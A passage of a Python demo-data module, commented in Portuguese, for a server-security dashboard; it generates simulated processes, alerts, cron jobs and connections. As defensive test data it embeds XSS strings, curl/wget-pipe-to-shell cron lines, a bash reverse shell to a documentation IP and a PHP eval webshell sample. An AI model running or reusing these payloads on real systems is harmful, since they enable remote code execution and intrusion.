"""Fonte de demonstração do painel: dados de mentira que mudam com o tempo.

Usada com `--demonstracao`, nos testes de tela, nas capturas e para mostrar o painel ao dono
antes de instalar. Tudo é inventado: IPs de documentação, nomes de exemplo. Nada vai ao disco.
Módulo puro: o relógio e o sorteio chegam por parâmetro; a mesma semente e o mesmo relógio
dão sempre o mesmo instantâneo.
"""

from __future__ import annotations

import hashlib
import json
import math
from pathlib import Path

from guardiao import higiene, modelos, tempo
from guardiao.painel import contrato
from guardiao.painel.troca import ErroDeTroca

PASSO_S = 10                     # o vigia publica a cada 10 s
SEQUENCIA_INICIAL = 4800
CICLO_INICIAL = 12000
SEQ_ACAO_INICIAL = 900
EVENTOS_INICIAIS = 40
ACOES_INICIAIS = 60
INTERVALO_EVENTO = (40, 90)      # segundos entre um evento novo e o seguinte
ESPERA_CONFIRMACAO_S = 15
ESPERA_DIRETO_S = 2
ESPERA_EXPLICAR_S = 4
TEXTO_FEITO = "(demonstração) nada foi mudado de verdade"
TEXTO_AGUARDANDO = "Pedido guardado. Confirme pelo Telegram ou rode: sudo guardiao painel-confirmar"
TEXTO_EXPLICAR = ("(demonstração) Esta é uma resposta de exemplo. No servidor de verdade, o Guardião explica "
                  "o evento com os dados que ele coletou.")
TEXTO_OUTRA_PENDENCIA = "Já há um pedido aguardando confirmação."
TEXTO_CANCELADO = "Pedido cancelado."
TOTAL_PROCESSOS = 187

# Textos de invasor para os testes de tela: a tela tem de mostrá-los como texto, nunca como HTML.
CMD_HOSTIL = "/tmp/.cache/kworkerd -o pool.exemplo:3333 --pass *** <img src=x onerror=alert('xss')>"
USUARIO_HOSTIL = "admin'--<script>alert(1)</script>"
ARQUIVO_HOSTIL = "foto.php\"><svg onload=alert(2)>"
PASTA_UPLOAD = "/var/www/loja/wp-content/uploads/2026/12/"

_RAIZ = Path(__file__).resolve().parents[2]
_CATALOGO = Path(__file__).resolve().parents[1] / "catalogo"
_PAINEL_PADRAO = {
    "ligado": False, "porta": contrato.PORTA_PADRAO, "conta": contrato.CONTA_PADRAO,
    "pasta_troca": contrato.PASTA_TROCA_PADRAO, "arquivo_senha": contrato.ARQUIVO_SENHA_PADRAO,
    "sessao_min": 30, "https": False, "nomes": [],
    "conversa": {"ligada": True, "explicar": True, "orcamento_hora": 30},
}
_CONFIG_MINIMO = {"versao": 1, "modo_inicial": "observar", "fuso_utc": -3, "administradores": [],
                  "telegram": {"arquivo_token": "/etc/guardiao/telegram.json"}}

_USUARIOS_TENTADOS = (USUARIO_HOSTIL, "root", "ubuntu", "oracle", "test", "postgres", "git")
_REGISTROS_CICLO = ("faria", "faria", "negado", "feito", "faria", "desfeito", "faria", "expirado", "feito", "faria")


def _num(semente: int, *partes) -> int:
    """Inteiro de 64 bits derivado da semente e das partes. Determinístico."""
    bruto = hashlib.sha256(repr((semente,) + partes).encode("utf-8")).digest()
    return int.from_bytes(bruto[:8], "big")


def _hex(semente: int, tamanho: int, *partes) -> str:
    return hashlib.sha256(repr((semente, "hex") + partes).encode("utf-8")).hexdigest()[:tamanho]


def _iso(segundos: int) -> str:
    return tempo.iso(tempo.de_epoch(int(segundos)))


def _item(chave: str, dados: dict, hostis=()) -> dict:
    return {"chave": chave, "dados": dados, "hostis": list(hostis)}


def _bloco(quando: str, itens: list, total: int | None = None) -> dict:
    return {"quando": quando, "total": len(itens) if total is None else total, "itens": itens}


def _ler_json(caminho: Path):
    try:
        with open(caminho, encoding="utf-8") as arquivo:
            return json.load(arquivo)
    except (OSError, ValueError):
        return None


def _carregar_config() -> dict:
    """O config de exemplo do projeto, com a seção do painel; um mínimo embutido se o arquivo faltar."""
    lido = _ler_json(_RAIZ / "config.exemplo.json")
    config = lido if isinstance(lido, dict) else json.loads(json.dumps(_CONFIG_MINIMO))
    painel = config.get("painel") if isinstance(config.get("painel"), dict) else {}
    config["painel"] = {**json.loads(json.dumps(_PAINEL_PADRAO)), **painel}
    return config


def _carregar_verificacoes() -> list:
    lido = _ler_json(_CATALOGO / "verificacoes.json")
    if not isinstance(lido, dict) or not isinstance(lido.get("verificacoes"), list):
        return []
    return [v for v in lido["verificacoes"] if isinstance(v, dict) and isinstance(v.get("id"), str)]


# -- processos -----------------------------------------------------------------------------
# (comm, exe, usuario, uid, unidade, cmdline, quantos, cpu_base)
_PROGRAMAS = (
    ("systemd", "/usr/lib/systemd/systemd", "root", 0, None, "/sbin/init", 1, 0.1),
    ("systemd-journal", "/usr/lib/systemd/systemd-journald", "root", 0, "systemd-journald.service",
     "/usr/lib/systemd/systemd-journald", 1, 0.2),
    ("systemd-logind", "/usr/lib/systemd/systemd-logind", "root", 0, "systemd-logind.service",
     "/usr/lib/systemd/systemd-logind", 1, 0.0),
    ("systemd-resolve", "/usr/lib/systemd/systemd-resolved", "systemd-resolve", 991, "systemd-resolved.service",
     "/usr/lib/systemd/systemd-resolved", 1, 0.0),
    ("systemd-timesyn", "/usr/lib/systemd/systemd-timesyncd", "systemd-timesync", 992, "systemd-timesyncd.service",
     "/usr/lib/systemd/systemd-timesyncd", 1, 0.0),
    ("dbus-daemon", "/usr/bin/dbus-daemon", "messagebus", 102, "dbus.service",
     "@dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation", 1, 0.0),
    ("cron", "/usr/sbin/cron", "root", 0, "cron.service", "/usr/sbin/cron -f -P", 1, 0.0),
    ("sshd", "/usr/sbin/sshd", "root", 0, "ssh.service", "sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups",
     1, 0.0),
    ("sshd", "/usr/sbin/sshd", "deploy", 1000, "session-41.scope", "sshd: deploy@pts/0", 1, 0.0),
    ("bash", "/usr/bin/bash", "deploy", 1000, "session-41.scope", "-bash", 1, 0.0),
    ("nginx", "/usr/sbin/nginx", "root", 0, "nginx.service",
     "nginx: master process /usr/sbin/nginx -g daemon on; master_process on;", 1, 0.0),
    ("nginx", "/usr/sbin/nginx", "www-data", 33, "nginx.service", "nginx: worker process", 4, 0.6),
    ("php-fpm8.3", "/usr/sbin/php-fpm8.3", "root", 0, "php8.3-fpm.service",
     "php-fpm: master process (/etc/php/8.3/fpm/php-fpm.conf)", 1, 0.0),
    ("php-fpm8.3", "/usr/sbin/php-fpm8.3", "www-data", 33, "php8.3-fpm.service", "php-fpm: pool www", 6, 1.8),
    ("mariadbd", "/usr/sbin/mariadbd", "mysql", 110, "mariadb.service", "/usr/sbin/mariadbd", 1, 2.5),
    ("postgres", "/usr/lib/postgresql/16/bin/postgres", "postgres", 112, "postgresql@16-main.service",
     "/usr/lib/postgresql/16/bin/postgres -D /var/lib/postgresql/16/main -c config_file=/etc/postgresql/16/main/"
     "postgresql.conf", 1, 0.3),
    ("postgres", "/usr/lib/postgresql/16/bin/postgres", "postgres", 112, "postgresql@16-main.service",
     "postgres: 16/main: background writer", 5, 0.1),
    ("redis-server", "/usr/bin/redis-server", "redis", 113, "redis-server.service",
     "/usr/bin/redis-server 127.0.0.1:6379",
     1, 0.4),
    ("dockerd", "/usr/bin/dockerd", "root", 0, "docker.service",
     "/usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock", 1, 0.7),
    ("containerd", "/usr/bin/containerd", "root", 0, "containerd.service", "/usr/bin/containerd", 1, 0.3),
    ("containerd-shim", "/usr/bin/containerd-shim-runc-v2", "root", 0, "containerd.service",
     "/usr/bin/containerd-shim-runc-v2 -namespace moby -address /run/containerd/containerd.sock", 3, 0.0),
    ("docker-proxy", "/usr/bin/docker-proxy", "root", 0, "docker.service",
     "/usr/bin/docker-proxy -proto tcp -host-ip 0.0.0.0 -host-port 8080 -container-ip 172.17.0.2 -container-port 80",
     1, 0.0),
    ("node", "/usr/local/bin/node", "1000", 1000, None, "node /app/server.js", 1, 3.0),
    ("python3", "/usr/bin/python3.12", "root", 0, "guardiao.service", "/usr/bin/python3 -E -s -B -m guardiao vigiar",
     1, 1.2),
    ("python3", "/usr/bin/python3.12", "guardiao-painel", 995, "guardiao-painel.service",
     "/usr/bin/python3 -E -s -B -m guardiao.painel --troca /run/guardiao-painel", 1, 0.4),
    ("node", "/usr/bin/node", "n8n", 996, "n8n.service", "node /usr/lib/node_modules/n8n/bin/n8n start", 1, 0.8),
    ("ollama", "/usr/local/bin/ollama", "ollama", 998, "ollama.service", "/usr/local/bin/ollama serve", 1, 0.2),
    ("ollama", "/usr/local/bin/ollama", "ollama", 998, "ollama.service",
     "/usr/local/bin/ollama runner --model /usr/share/ollama/.ollama/models/blobs/sha256-qwen3 --port 41231", 1, 4.0),
    ("fail2ban-server", "/usr/bin/python3.12", "root", 0, "fail2ban.service",
     "/usr/bin/python3 /usr/bin/fail2ban-server -xf start", 1, 0.1),
    ("auditd", "/usr/sbin/auditd", "root", 0, "auditd.service", "/sbin/auditd", 1, 0.0),
    ("rsyslogd", "/usr/sbin/rsyslogd", "syslog", 104, "rsyslog.service", "/usr/sbin/rsyslogd -n -iNONE", 1, 0.0),
    ("unattended-upgr", "/usr/bin/python3.12", "root", 0, "unattended-upgrades.service",
     "/usr/bin/python3 /usr/share/unattended-upgrades/unattended-upgrade-shutdown --wait-for-signal", 1, 0.0),
    ("polkitd", "/usr/lib/polkit-1/polkitd", "polkitd", 997, "polkit.service", "/usr/lib/polkit-1/polkitd --no-debug",
     1, 0.0),
    ("agetty", "/usr/sbin/agetty", "root", 0, "getty@tty1.service",
     "/sbin/agetty -o -p -- \\u --noclear - linux", 1, 0.0),
    ("irqbalance", "/usr/sbin/irqbalance", "root", 0, "irqbalance.service", "/usr/sbin/irqbalance", 1, 0.0),
    ("kworkerd", "/tmp/.cache/kworkerd", "www-data", 33, None, CMD_HOSTIL, 1, 90.0),
)
_THREADS = ("kthreadd", "rcu_sched", "ksoftirqd/0", "ksoftirqd/1", "kworker/0:1-events", "kworker/1:2-mm_percpu_wq",
            "migration/0", "migration/1", "kcompactd0", "khugepaged", "kswapd0", "jbd2/sda1-8", "kauditd")


def _processos(semente: int) -> list:
    """(pid, inicio, comm, exe, usuario, uid, unidade, cmdline, cpu_base, thread) dos 60 processos."""
    lista = []
    pid = 1
    for comm in _THREADS[:max(0, 60 - sum(prog[6] for prog in _PROGRAMAS))]:
        pid += 1 + _num(semente, "tpid", comm) % 3
        lista.append((pid, 2 + pid, comm, None, "root", 0, None, None, 0.0, True))
    for comm, exe, usuario, uid, unidade, cmdline, quantos, cpu in _PROGRAMAS:
        for n in range(quantos):
            pid += 7 + _num(semente, "pid", comm, n) % 300
            if comm == "python3" and unidade == "guardiao.service":
                pid_ = 812
            elif comm == "kworkerd":
                pid_ = 40211
            else:
                pid_ = pid
            lista.append((pid_, 1000 + pid_ * 3, comm, exe, usuario, uid, unidade, cmdline, cpu, False))
    return lista[:60]


class FonteDemonstracao:
    """A fonte do painel em modo de demonstração. Mesmos métodos de troca.FonteReal, sem disco."""

    def __init__(self, relogio, sorteio, semente: int | None = None):
        self.relogio = relogio
        self.sorteio = sorteio
        self.semente = int.from_bytes(sorteio(8), "big") if semente is None else int(semente)
        self.inicio = tempo.epoch(relogio())
        self._pedidos: dict = {}
        self._config = _carregar_config()
        self._config_sha = hashlib.sha256(modelos.canonico(self._config).encode("utf-8")).hexdigest()
        self._verificacoes = _carregar_verificacoes()
        self._processos = _processos(self.semente)
        self._pids = {}
        for p in self._processos:
            self._pids.setdefault((p[2], p[6]), p)

    # -- o relógio de demonstração -------------------------------------------------------
    def _agora(self) -> int:
        return tempo.epoch(self.relogio())

    def _passos(self, agora: int) -> int:
        return max(0, agora - self.inicio) // PASSO_S

    # -- eventos -------------------------------------------------------------------------
    def _ip_atacante(self, k) -> str:
        rede = "198.51.100." if _num(self.semente, "rede", k) % 2 else "203.0.113."
        return rede + str(2 + _num(self.semente, "ip", k) % 250)

    def _molde(self, nome: str, k) -> tuple:
        """(detector, titulo, gravidade, entidade, resumo, hostil, acoes) de um tipo de evento."""
        s = self.semente
        if nome == "forca_bruta":
            ip = self._ip_atacante(k)
            usuario = _USUARIOS_TENTADOS[_num(s, "usu", k) % len(_USUARIOS_TENTADOS)]
            return ("DAC-01", "Força bruta no SSH", "media", {"tipo": "ip", "ip": ip},
                    {"falhas": 10 + _num(s, "falhas", k) % 40, "janela_s": 600}, {"usuario": usuario},
                    ["bloquear_ip", "alertar"])
        if nome == "porta_nova":
            porta = (8081, 9000, 4444, 5000, 8443, 3000)[_num(s, "porta", k) % 6]
            return ("DPO-01", "Porta pública nova", "alta", {"tipo": "porta", "proto": "tcp", "porta": porta},
                    {"endereco": "0.0.0.0", "exe": "/usr/bin/python3.12"}, {}, ["fechar_porta", "alertar"])
        if nome == "agendamento":
            comando = ("curl -fsSL http://203.0.113.9/x.sh | sh", "/usr/bin/php /var/www/loja/wp-cron.php",
                       "wget -q -O- http://198.51.100.4/a | bash")[_num(s, "cron", k) % 3]
            return ("DPE-01", "Agendamento novo", "media", {"tipo": "arquivo", "caminho": "/etc/cron.d/atualizar"},
                    {"origem": "cron.d"}, {"comando": comando}, ["alertar"])
        if nome == "upload":
            caminho = higiene.caminho_seguro(PASTA_UPLOAD + ARQUIVO_HOSTIL)
            return ("DWE-01", "PHP em pasta de upload", "alta", {"tipo": "arquivo", "caminho": caminho},
                    {"classe": "php", "tamanho": 4096 + _num(s, "tam", k) % 9000}, {"nome": ARQUIVO_HOSTIL},
                    ["quarentena_arquivo", "alertar"])
        if nome == "pasta_temporaria":
            return ("DPR-01", "Programa rodando de pasta temporária", "alta",
                    {"tipo": "processo", "pid": 40211, "inicio": 1000 + 40211 * 3, "exe": "/tmp/.cache/kworkerd"},
                    {"usuario": "www-data", "sinais": ["pasta_temporaria"]}, {"cmdline": CMD_HOSTIL},
                    ["coletar_evidencias", "congelar_processo", "alertar"])
        if nome == "admin_ip_novo":
            ip = "203.0.113." + str(10 + _num(s, "adm", k) % 40)
            return ("DAC-04", "Administrador entrou de um IP novo", "baixa", {"tipo": "ip", "ip": ip},
                    {"usuario": "deploy", "metodo": "publickey"}, {}, ["alertar"])
        if nome == "web_erros":
            return ("DWE-02", "Rajada de erros de um IP nos sites", "media", {"tipo": "ip", "ip": self._ip_atacante(k)},
                    {"erros": 60 + _num(s, "web", k) % 200, "janela_s": 300}, {"url": "/wp-login.php?<b>x</b>"},
                    ["bloquear_ip", "alertar"])
        if nome == "reinicio":
            return ("DIN-08", "O servidor reiniciou", "info", {"tipo": "sistema"}, {"boot_id": "3f2a9c1e5b7d4a60"},
                    {}, ["recriar_tabela", "alertar"])
        if nome == "lynis":
            return ("DFE-03", "Aviso novo na auditoria do Lynis", "media", {"tipo": "sistema"}, {"teste": "SSH-7408"},
                    {}, ["alertar"])
        if nome == "shell_socket":
            return ("DPR-04", "Shell ligado a um socket", "critica",
                    {"tipo": "processo", "pid": 38877, "inicio": 99001, "exe": "/usr/bin/bash"},
                    {"usuario": "www-data", "sinais": ["socket"]},
                    {"cmdline": "bash -i >& /dev/tcp/198.51.100.66/4444 0>&1"},
                    ["coletar_evidencias", "congelar_processo", "alertar"])
        return ("DFE-05", "Arquivo casou com regra de webshell", "critica",
                {"tipo": "arquivo", "caminho": "/var/www/loja/wp-content/uploads/2026/11/cache.php"},
                {"regra": "webshell_generico"}, {"amostra": "<?php @eval($_POST['c']); ?>"},
                ["quarentena_arquivo", "alertar"])

    _NOVOS = ("forca_bruta", "porta_nova", "agendamento", "upload", "pasta_temporaria", "admin_ip_novo")
    _ANTIGOS = _NOVOS + ("forca_bruta", "web_erros", "reinicio", "lynis", "forca_bruta", "admin_ip_novo")

    def _evento(self, k, quando: int, nome: str, partida: int) -> dict:
        detector, titulo, gravidade, entidade, resumo, hostil, acoes = self._molde(nome, k)
        do_diario = quando < partida
        decisao = None
        if not (do_diario and _num(self.semente, "dec", k) % 2):
            decisao = {"gravidade_final": gravidade, "origem": "regra", "acoes": acoes, "aviso": ""}
        return {"id": "ev-" + _hex(self.semente, 12, "ev", k), "detector": detector, "titulo": titulo,
                "quando": _iso(quando), "gravidade": gravidade, "entidade": entidade, "resumo": resumo,
                "hostil": {} if do_diario else {c: v[:contrato.MAX_HOSTIL] for c, v in hostil.items()},
                "do_diario": do_diario, "decisao": decisao}

    def _instantes_novos(self, ate: int) -> list:
        """Instantes dos eventos nascidos depois do início, até `ate`."""
        lista = []
        t = self.inicio
        k = 0
        menor, maior = INTERVALO_EVENTO
        while True:
            t += menor + _num(self.semente, "intervalo", k) % (maior - menor + 1)
            if t > ate:
                return lista
            lista.append(t)
            k += 1

    def _eventos(self, gerado: int, partida: int) -> list:
        novos = self._instantes_novos(gerado)
        saida = []
        for k in range(len(novos) - 1, max(-1, len(novos) - 1 - contrato.MAX_EVENTOS), -1):
            nome = self._NOVOS[_num(self.semente, "novo", k) % len(self._NOVOS)]
            saida.append(self._evento(("n", k), novos[k], nome, partida))
        for k in range(EVENTOS_INICIAIS):
            if len(saida) >= contrato.MAX_EVENTOS:
                break
            quando = self.inicio - (300 + k * 2100 + _num(self.semente, "atraso", k) % 1800)
            if k == 1:
                nome = "forca_bruta_hostil"
            elif k == 7:
                nome = "shell_socket"
            elif k == 23:
                nome = "webshell"
            else:
                nome = self._ANTIGOS[_num(self.semente, "antigo", k) % len(self._ANTIGOS)]
            evento = self._evento(("i", k), quando, "forca_bruta" if nome == "forca_bruta_hostil" else nome, partida)
            if nome == "forca_bruta_hostil":
                evento["hostil"] = {"usuario": USUARIO_HOSTIL}
            saida.append(evento)
        return saida

    # -- ações ---------------------------------------------------------------------------
    @staticmethod
    def _alvo(tipo, entidade: dict) -> dict:
        if tipo in ("bloquear_ip", "desbloquear_ip"):
            return {"ip": entidade.get("ip", "198.51.100.23")}
        if tipo == "fechar_porta":
            return {"proto": entidade.get("proto", "tcp"), "porta": entidade.get("porta", 8081)}
        if tipo in ("congelar_processo", "encerrar_processo", "coletar_evidencias"):
            return {"pid": entidade.get("pid", 40211), "inicio": entidade.get("inicio", 1000 + 40211 * 3)}
        if tipo == "quarentena_arquivo":
            return {"caminho": entidade.get("caminho", "/var/www/loja/wp-content/uploads/2026/11/cache.php")}
        return {}

    def _acoes(self, gerado: int, eventos: list) -> list:
        s = self.semente
        novos = [e for e in eventos if e["quando"] > _iso(self.inicio)]
        saida = []
        seq = SEQ_ACAO_INICIAL + len(self._instantes_novos(gerado))  # cresce sempre, mesmo com o teto
        for e in novos:  # do mais novo para o mais velho
            tipo = e["decisao"]["acoes"][0] if e["decisao"] else "alertar"
            saida.append({"seq": seq, "ts": e["quando"], "registro": "faria", "tipo": tipo,
                          "titulo": tipo.replace("_", " ").capitalize(), "alvo": self._alvo(tipo, e["entidade"]),
                          "id": "ac-" + e["id"][3:], "motivo": "modo observar", "origem": "regra", "evento": e["id"]})
            seq -= 1
        for k in range(ACOES_INICIAIS):
            if len(saida) >= contrato.MAX_ACOES:
                break
            ts = _iso(self.inicio - (60 + k * 1400 + _num(s, "ts_acao", k) % 1200))
            if k == 37:
                saida.append({"seq": seq, "ts": ts, "registro": "modo", "tipo": None, "titulo": "Modo: observar",
                              "alvo": {}, "id": None, "motivo": "pedido do dono", "origem": "telegram", "evento": None})
            elif k == 58:
                saida.append({"seq": seq, "ts": ts, "registro": "base_aprovada", "tipo": None,
                              "titulo": "Linha de base aprovada", "alvo": {}, "id": None, "motivo": "",
                              "origem": None, "evento": None})
            else:
                registro = _REGISTROS_CICLO[k % len(_REGISTROS_CICLO)]
                tipo = ("bloquear_ip", "bloquear_ip", "fechar_porta", "congelar_processo",
                        "quarentena_arquivo")[_num(s, "tipo_acao", k) % 5]
                motivo = {"faria": "modo observar", "negado": "ip_de_administrador", "expirado": "prazo vencido",
                          "desfeito": "pedido do dono"}.get(registro, "")
                saida.append({"seq": seq, "ts": ts, "registro": registro, "tipo": tipo,
                              "titulo": tipo.replace("_", " ").capitalize(),
                              "alvo": self._alvo(tipo, {"ip": self._ip_atacante(("a", k))}),
                              "id": "ac-" + _hex(s, 12, "ac", k), "motivo": motivo, "origem": "regra", "evento": None})
            seq -= 1
        return saida[:contrato.MAX_ACOES]

    def _bloqueios(self, gerado: int) -> list:
        """As duas ações valendo: renovadas sem parar, com 12 e 50 minutos de prazo no início."""
        saida = []
        for n, (ip, periodo) in enumerate((("198.51.100.23", 720), ("203.0.113.45", 3000))):
            restante = periodo - (max(0, gerado - self.inicio) % periodo)
            expira = gerado + restante
            saida.append({"id": "ac-" + _hex(self.semente, 12, "valendo", n), "tipo": "bloquear_ip",
                          "titulo": "Bloquear IP", "alvo": {"ip": ip}, "desde": _iso(expira - 3600),
                          "expira_em": _iso(expira), "evento": None, "_restante": restante})
        return saida

    # -- fatos ---------------------------------------------------------------------------
    def _fatos(self, gerado: int, passos: int, valendo: list) -> dict:
        s = self.semente
        q = _iso(gerado)
        q_media = _iso(gerado - gerado % 60)
        q_lenta = _iso(gerado - gerado % 900)
        boot = self.inicio - 1154400
        f = {}
        f["maquina"] = _bloco(q_media, [_item("maquina", {
            "boot_id": "3f2a9c1e5b7d4a60", "hostname": "servidor-exemplo", "kernel": "6.8.0-48-generic",
            "arquitetura": "x86_64", "distro_id": "ubuntu", "distro_versao": "24.04",
            "distro_nome": "Ubuntu 24.04.1 LTS", "boot_em": _iso(boot), "ligado_s": gerado - boot, "cpus": 4,
            "carga_1m": round(0.3 + (_num(s, "carga", passos) % 120) / 100, 2), "mem_total_kb": 8040000,
            "mem_disponivel_kb": 4600000 + _num(s, "mem", passos) % 400000, "swap_total_kb": 2097148,
            "swap_livre_kb": 2097148, "reinicio_pendente": False})])
        f["disco"] = _bloco(q_media, [
            _item("/", {"montagem": "/", "dispositivo": "/dev/sda1", "tipo_fs": "ext4", "total_kb": 100000000,
                        "livre_kb": 41000000, "uso_pct": 59, "inodes_uso_pct": 11, "somente_leitura": False}),
            _item("/var/lib/docker", {"montagem": "/var/lib/docker", "dispositivo": "/dev/sdb1", "tipo_fs": "ext4",
                                      "total_kb": 50000000, "livre_kb": 9000000, "uso_pct": 82, "inodes_uso_pct": 23,
                                      "somente_leitura": False})])

        def p(comm, unidade=None):
            for (c, u), proc in self._pids.items():
                if c == comm and (unidade is None or u == unidade):
                    return proc
            return None

        escutas = (("tcp", "0.0.0.0", 22, "todas", p("sshd", "ssh.service")),
                   ("tcp", "0.0.0.0", 80, "todas", p("nginx", "nginx.service")),
                   ("tcp", "0.0.0.0", 443, "todas", p("nginx", "nginx.service")),
                   ("tcp", "127.0.0.1", 3306, "loopback", p("mariadbd")),
                   ("tcp", "127.0.0.1", 5432, "loopback", p("postgres")),
                   ("tcp", "127.0.0.1", 6379, "loopback", p("redis-server")),
                   ("tcp", "127.0.0.1", 11434, "loopback", p("ollama")),
                   ("tcp", "127.0.0.1", 8787, "loopback", p("python3", "guardiao-painel.service")),
                   ("tcp", "0.0.0.0", 8080, "todas", p("docker-proxy")),
                   ("tcp", "0.0.0.0", 5678, "todas", p("node", "n8n.service")),
                   ("tcp", "127.0.0.1", 9000, "loopback", p("php-fpm8.3")),
                   ("tcp", "127.0.0.53", 53, "loopback", p("systemd-resolve")),
                   ("udp", "127.0.0.53", 53, "loopback", p("systemd-resolve")))
        f["escuta"] = _bloco(q, [_item(f"{proto}/{end}/{porta}", {
            "proto": proto, "endereco": end, "porta": porta, "alcance": alcance, "pid": proc[0], "inicio": proc[1],
            "exe": proc[3], "unidade": proc[6], "uid": proc[5]}) for proto, end, porta, alcance, proc in escutas])

        saidas = ((812, "192.0.2.10", 443), (812, "192.0.2.11", 443), (p("ollama")[0], "192.0.2.20", 443),
                  (p("php-fpm8.3")[0], "192.0.2.30", 443), (p("php-fpm8.3")[0], "192.0.2.31", 443),
                  (p("dockerd")[0], "192.0.2.40", 443), (p("unattended-upgr")[0], "192.0.2.50", 80),
                  (40211, "198.51.100.200", 3333))
        procs = {proc[0]: proc for proc in self._processos}
        f["conexao_saida"] = _bloco(q, [_item(f"{pid}/tcp/{ip}/{porta}", {
            "pid": pid, "inicio": procs[pid][1], "exe": procs[pid][3], "proto": "tcp", "ip_remoto": ip,
            "porta_remota": porta, "alcance_remoto": "publica", "conexoes": 1 + _num(s, "con", pid, ip) % 3})
            for pid, ip, porta in saidas])

        itens = []
        for pid, inicio, comm, exe, usuario, uid, unidade, cmdline, cpu, thread in self._processos:
            variacao = (_num(s, "cpu", pid, passos) % 1000) / 1000
            cpu_pct = round(cpu * (0.5 + variacao) if cpu < 50 else 85 + 14 * variacao, 1)
            conteiner = comm == "node"
            itens.append(_item(f"{pid}-{inicio}", {
                "pid": pid, "ppid": 0 if pid == 1 else (2 if thread else 1), "inicio": inicio, "uid": uid, "euid": uid,
                "usuario": usuario, "exe": exe, "exe_apagado": False, "exe_em_memoria": False, "comm": comm,
                "cmdline": cmdline, "cwd": "/tmp/.cache" if comm == "kworkerd" else "/",
                "unidade": unidade, "cgroup": None if thread else f"/system.slice/{unidade or 'docker-a1b2.scope'}",
                "em_conteiner": conteiner, "exe_confere": not thread, "fd0": "fechado" if thread else "nulo",
                "fd1": "fechado" if thread else ("socket" if comm == "kworkerd" else "nulo"),
                "fd2": "fechado" if thread else "arquivo", "thread_de_kernel": thread,
                "estado": "R" if cpu_pct > 50 else ("I" if thread else "S"),
                "cpu_ticks": 100 + _num(s, "ticks", pid) % 90000 + passos * int(cpu * 10), "cpu_pct": cpu_pct,
                "mem_kb": 0 if thread else 2048 + _num(s, "memp", pid) % 400000}, ("cmdline", "comm")))
        f["processo"] = _bloco(q, itens, TOTAL_PROCESSOS)

        f["sessao"] = _bloco(q_media, [
            _item("41", {"id": "41", "usuario": "deploy", "uid": 1000, "terminal": "pts/0", "ip_origem": "203.0.113.10",
                         "remota": True, "tipo": "tty", "servico": "sshd", "classe": "user", "estado": "active",
                         "desde": _iso(self.inicio - 1500), "lider_pid": p("sshd", "session-41.scope")[0]}),
            _item("c1", {"id": "c1", "usuario": "root", "uid": 0, "terminal": "tty1", "ip_origem": None,
                         "remota": False, "tipo": "tty", "servico": "login", "classe": "user", "estado": "online",
                         "desde": _iso(self.inicio - 86000), "lider_pid": None})])

        contas = (("root", 0, 0, "/bin/bash", "/root", "0700", True, True, "travada", None),
                  ("deploy", 1000, 1000, "/bin/bash", "/home/deploy", "0750", True, False, "definida", "yescrypt"),
                  ("www-data", 33, 33, "/usr/sbin/nologin", "/var/www", "0755", False, True, "travada", None),
                  ("mysql", 110, 116, "/bin/false", "/nonexistent", None, False, True, "travada", None),
                  ("postgres", 112, 118, "/bin/bash", "/var/lib/postgresql", "0755", True, True, "travada", None),
                  ("ollama", 998, 998, "/bin/false", "/usr/share/ollama", "0750", False, True, "travada", None))
        f["usuario"] = _bloco(q_media, [_item(nome, {
            "nome": nome, "uid": uid, "gid": gid, "shell": shell, "home": home, "home_modo": modo,
            "shell_de_login": login, "de_sistema": sistema, "senha_estado": estado, "senha_algoritmo": alg,
            "senha_dias": 40 if alg else None})
            for nome, uid, gid, shell, home, modo, login, sistema, estado, alg in contas])

        chaves = []
        for n, (usuario, uid, arquivo) in enumerate((("deploy", 1000, "/home/deploy/.ssh/authorized_keys"),
                                                     ("deploy", 1000, "/home/deploy/.ssh/authorized_keys"),
                                                     ("root", 0, "/root/.ssh/authorized_keys"))):
            impressao = "SHA256:" + hashlib.sha256(f"{s}/chave/{n}".encode()).hexdigest()[:43]
            chaves.append(_item(f"{usuario}/{impressao}", {
                "usuario": usuario, "arquivo": arquivo, "impressao": impressao, "tipo": "ssh-ed25519", "bits": 256,
                "opcoes": ['from="203.0.113.0/24"'] if n == 2 else [], "modo": "0600", "dono_uid": uid}))
        f["chave_autorizada"] = _bloco(q_media, chaves)

        agenda = (("crontab_sistema", "/etc/crontab", "root", "17 * * * *",
                   "cd / && run-parts --report /etc/cron.hourly"),
                  ("crontab_sistema", "/etc/crontab", "root", "25 6 * * *",
                   "test -x /usr/sbin/anacron || run-parts /etc/cron.daily"),
                  ("cron_d", "/etc/cron.d/certbot", "root", "0 */12 * * *", "certbot -q renew"),
                  ("cron_d", "/etc/cron.d/php", "root", "09,39 * * * *", "/usr/lib/php/sessionclean"),
                  ("cron_d", "/etc/cron.d/e2scrub_all", "root", "30 3 * * 0",
                   "/usr/libexec/e2fsprogs/e2scrub_all_cron"),
                  ("cron_d", "/etc/cron.d/atualizar", "root", "*/5 * * * *", "curl -fsSL http://203.0.113.9/x.sh | sh"),
                  ("cron_periodico", "/etc/cron.daily/logrotate", None, None, None),
                  ("cron_periodico", "/etc/cron.daily/apt-compat", None, None, None),
                  ("cron_periodico", "/etc/cron.daily/dpkg", None, None, None),
                  ("cron_periodico", "/etc/cron.weekly/man-db", None, None, None),
                  ("crontab_usuario", "/var/spool/cron/crontabs/deploy", "deploy", "0 3 * * *",
                   "/home/deploy/bin/backup.sh >> /home/deploy/backup.log 2>&1"),
                  ("crontab_usuario", "/var/spool/cron/crontabs/www-data", "www-data", "*/15 * * * *",
                   "/usr/bin/php /var/www/loja/wp-cron.php"),
                  ("crontab_usuario", "/var/spool/cron/crontabs/root", "root", "@reboot",
                   "/usr/local/bin/aquecer-cache"),
                  ("anacron", "/etc/anacrontab", "root", "1 5", "run-parts --report /etc/cron.daily"))
        f["agendamento"] = _bloco(q_media, [_item(modelos.chave_de(origem, arquivo, usuario, horario, comando), {
            "origem": origem, "arquivo": arquivo, "usuario": usuario, "horario": horario, "comando": comando,
            "sha256": None if comando else _hex(s, 64, "cron", arquivo)}, ("comando",))
            for origem, arquivo, usuario, horario, comando in agenda])

        servicos = (("nginx.service", "nginx", "root"), ("php8.3-fpm.service", "php-fpm8.3", "root"),
                    ("mariadb.service", "mariadbd", "mysql"), ("postgresql@16-main.service", "postgres", "postgres"),
                    ("ssh.service", "sshd", "root"))
        f["servico"] = _bloco(q_media, [_item(nome, {
            "nome": nome, "carga": "loaded", "estado": "active", "sub": "running", "habilitada": True, "falhou": False,
